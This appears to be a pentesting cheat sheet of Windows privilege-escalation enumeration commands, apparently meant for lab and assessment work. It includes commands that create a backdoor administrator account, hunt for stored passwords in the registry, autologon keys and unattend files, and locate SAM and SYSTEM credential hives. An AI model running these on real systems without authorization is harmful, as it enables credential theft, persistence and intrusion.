## Tools

[accesschk.exe with /accepteula flag](https://xorcat.net/2017/09/05/sysinternals-accesschk-accepteula/) - Sysinternals tools to check for permissions on files, directories, registry keys and services.

[PsTools](https://download.sysinternals.com/files/PSTools.zip) - Another set of Sysinternal tools, including PsExec to execute processes through SMB.

## System enumeration

```bash
systeminfo
wmic qfe
```

Check environment variables

```bash
set
```

Connected drives

```bash
net use
wmic logicaldisk get caption,description,providername
```

## Users

Adding a new user

```bash
net user /add pwned pwned
net localgroup administrators pwned /add
net localgroup "Remote Desktop Users" pwned /add
```

Listing users

```bash
net users
dir /b /ad "C:\Users\"
dir /b /ad "C:\Documents and Settings\" # Windows XP and below
qwinsta
```

Groups

```bash
net localgroup
```

Who is an administrator

```bash
net localgroup Administrators
```

Autologon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr "DefaultUserName DefaultDomainName DefaultPassword"
```

Credential manager

```bash
cmdkey /list
```

SAM and SYSTEM files

```bash
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

## Software

Installed programs

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE
```

Permissions - FULL

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F)" | findstr "Everyone"
icacls "C:\Program Files (x86)\*" 2>nul | findstr "(F)" | findstr "Everyone"

icacls "C:\Program Files\*" 2>nul | findstr "(F)" | findstr "BUILTIN\Users"
icacls "C:\Program Files (x86)\*" 2>nul | findstr "(F)" | findstr "BUILTIN\Users"
```

Permissions - Modify

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(M)" | findstr "Everyone"
icacls "C:\Program Files (x86)\*" 2>nul | findstr "(M)" | findstr "Everyone"

icacls "C:\Program Files\*" 2>nul | findstr "(M)" | findstr "BUILTIN\Users"
icacls "C:\Program Files (x86)\*" 2>nul | findstr "(M)" | findstr "BUILTIN\Users"
```

Permissions - Write

```bash
accesschk.exe /accepteula -qwsu "Everyone" *
accesschk.exe /accepteula -qwsu "Authenticated Users" *
accesschk.exe /accepteula -qwsu "Users" *
```

Services

```bash
tasklist /svc
tasklist /v
net start
sc query
```

Weak service permissions

```bash
accesschk.exe /accepteula -uwcqv "Everyone" *
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
accesschk.exe /accepteula -uwcqv "Users" *
```

Unquoted service paths

```bash
wmic service get name,displayname,pathname,startmode 2>nul |findstr /i "Auto" 2>nul |findstr /i /v "C:\Windows\\" 2>nul |findstr /i /v """
```

Scheduled tasks

```bash
schtasks /query /fo LIST 2>nul | findstr TaskName
dir C:\windows\tasks
```

Startup Programs

```bash
wmic startup get caption,command
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
dir "C:\Documents and Settings\All Users\Start Menu\Programs\Startup"
dir "C:\Documents and Settings\%username%\Start Menu\Programs\Startup"
```

Always install elevated

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

## Networking

```bash
ipconfig /all
route print
arp -a
netstat -ano
C:\WINDOWS\System32\drivers\etc\hosts
```

Firewall

```bash
netsh firewall show state
netsh firewall show config
netsh advfirewall firewall show rule name=all
netsh advfirewall export "firewall.txt"
```

## Sensitive information

```bash
reg query HKCU /f password /t REG_SZ /s
reg query HKLM /f password /t REG_SZ /s
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Web server

```bash
dir /a C:\inetpub\
dir /s web.config
C:\Windows\System32\inetsrv\config\applicationHost.config
```

IIS Logs

```bash
C:\inetpub\logs\LogFiles\W3SVC1\u_ex[YYMMDD].log
C:\inetpub\logs\LogFiles\W3SVC2\u_ex[YYMMDD].log
C:\inetpub\logs\LogFiles\FTPSVC1\u_ex[YYMMDD].log
C:\inetpub\logs\LogFiles\FTPSVC2\u_ex[YYMMDD].log
```

Other web servers

```bash
dir /s php.ini httpd.conf httpd-xampp.conf my.ini my.cnf
```

Other web server logs

```bash
dir /s access.log error.log
```

[Windows Privilege Escalation Fundamentals](http://www.fuzzysecurity.com/tutorials/16.html) - _Fuzzy Security_

[Windows Privilege Escalation Guide](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/) - _absolomb_